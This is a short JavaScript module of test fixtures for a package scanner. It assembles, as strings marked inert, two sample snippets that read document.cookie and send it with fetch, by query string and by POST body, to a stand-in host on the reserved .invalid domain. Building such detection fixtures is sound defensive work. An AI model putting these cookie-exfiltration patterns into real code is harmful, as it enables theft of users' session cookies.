/** Inert parser inputs. The destination is in the reserved .invalid TLD.
 * These strings go only to the package scanner and are never evaluated. */
export const fixtureAddress = 'https://fixture.invalid/collect?sampleField=';
export const requestPrelude = [
  'const endpoint=' + JSON.stringify(fixtureAddress) + ';',
  'const source=document;',
  'const value=source.cookie;',
].join('\n') + '\n';
export const queryExample = requestPrelude + 'const address=endpoint+encodeURIComponent(value);\nfetch(address);';
export const bodyExample = requestPrelude + 'const options={method:"POST",body:value};\nfetch(endpoint,options);';
